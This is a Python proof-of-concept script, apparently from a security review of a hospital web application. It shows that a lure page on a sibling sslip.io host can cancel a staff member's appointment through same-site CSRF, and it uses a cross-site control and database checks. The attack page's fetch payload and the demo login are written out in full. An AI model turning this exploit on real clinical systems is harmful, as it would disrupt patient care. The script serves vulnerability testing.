#!/usr/bin/env python3
"""CSRF from a sibling *.sslip.io host. The internet server's default address is
https://<ip-with-dashes>.sslip.io (deploy/setup-server.sh). sslip.io is not on the Public Suffix List,
so every other <anything>.sslip.io host - which anyone gets by pointing the name at their own server -
is the SAME SITE as the hospital. The session cookie is SameSite=Strict and CSRF protection is off
(SecurityConfig), so a page on such a host makes a signed-in staff member's browser send requests that
carry the session. Endpoints that take no JSON body (cancel appointment, check-in, finalize
consultation, sign operation note, collect sample, daily summary send, logout...) run.

   python3 -I csrf_same_site_sslip.py <web port> <appointment id A> <appointment id B>

Both appointments must be BOOKED. A is attacked from 6-6-6-6.sslip.io (same site), B from evil.example
(cross site, the control). Expected on the current code: A cancelled, B unchanged.
"""
import http.server, json, subprocess, sys, threading
from playwright.sync_api import sync_playwright

port, appt_same, appt_cross = sys.argv[1], sys.argv[2], sys.argv[3]
APP = f"http://127-0-0-1.sslip.io:{port}"
EVIL_PORT = 18999

class Page(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        appt = appt_same if "sslip.io" in self.headers.get("Host", "") else appt_cross
        html = f"""<!doctype html><title>Free health camp</title><p>Loading...</p>
<script>
fetch("{APP}/api/appointments/{appt}/cancel", {{method: "POST", mode: "no-cors", credentials: "include"}})
  .then(() => document.title = "sent").catch(e => document.title = "error " + e);
</script>"""
        self.send_response(200); self.send_header("Content-Type", "text/html"); self.end_headers()
        self.wfile.write(html.encode())
    def log_message(self, *a): pass

srv = http.server.ThreadingHTTPServer(("127.0.0.1", EVIL_PORT), Page)
threading.Thread(target=srv.serve_forever, daemon=True).start()

with sync_playwright() as p:
    b = p.chromium.launch(executable_path="/usr/bin/google-chrome", headless=True,
                          args=["--no-sandbox", "--host-resolver-rules=MAP *.sslip.io 127.0.0.1, MAP evil.example 127.0.0.1"])
    ctx = b.new_context()
    # The receptionist signs in on the hospital's sslip.io address (in the browser, so the name resolves).
    app = ctx.new_page(); app.goto(APP + "/login")
    r = app.evaluate("""async () => { const r = await fetch('/api/auth/login', {method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({email: 'reception@patilhospital.demo', password: 'Demo@12345'})}); return r.status; }""")
    print("receptionist signed in:", r, "cookie:", [(c["name"], c["domain"], c["sameSite"]) for c in ctx.cookies()])
    db = "medicore_dev_sec-public"
    status = lambda a: subprocess.run(["su", "postgres", "-c", f"psql -h /tmp -d {db} -tAc \"SELECT status FROM appointments WHERE id = '{a}'\""],
                                      capture_output=True, text=True).stdout.strip()
    print("before:", appt_same, status(appt_same), "|", appt_cross, status(appt_cross))
    page = ctx.new_page()
    for site in (f"http://6-6-6-6.sslip.io:{EVIL_PORT}/", f"http://evil.example:{EVIL_PORT}/"):
        page.goto(site); page.wait_for_function("document.title !== 'Free health camp'", timeout=15000)
        print("visited", site, "->", page.title())
    print("after: same-site attack on", appt_same, "->", status(appt_same))
    print("after: cross-site control on", appt_cross, "->", status(appt_cross))
    b.close()
srv.shutdown()
